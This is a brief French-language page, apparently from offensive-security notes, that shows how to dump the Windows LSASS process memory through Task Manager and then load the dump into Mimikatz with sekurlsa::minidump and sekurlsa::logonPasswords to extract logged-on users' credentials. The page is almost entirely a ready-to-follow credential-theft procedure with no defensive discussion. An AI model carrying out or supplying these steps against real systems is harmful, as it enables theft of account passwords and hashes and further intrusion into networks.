---
icon: key
---

# Extraction de LSASS via le gestionnaire des tâches

### Création du dump

Dans Windows :

```bash
Gestionnaire des tâches → Détails → lsass.exe → Créer un fichier de vidage
```

<figure><img src="../../.gitbook/assets/image (3300).png" alt=""><figcaption></figcaption></figure>

Le fichier est généralement créé dans :

* C:\Users\user1\AppData\Local\Temp

<figure><img src="../../.gitbook/assets/image (3301).png" alt="" width="481"><figcaption></figcaption></figure>

### Analyse du dump avec Mimikatz

On lance :

```powershell
.\mimikatz.exe
```

Puis on charge le dump :

```bash
sekurlsa::minidump C:\Users\user1\AppData\Local\Temp\lsass.DMP

sekurlsa::logonPasswords
```

Cela permet d’analyser les informations présentes dans le dump mémoire.

<figure><img src="../../.gitbook/assets/image (3302).png" alt=""><figcaption></figcaption></figure>
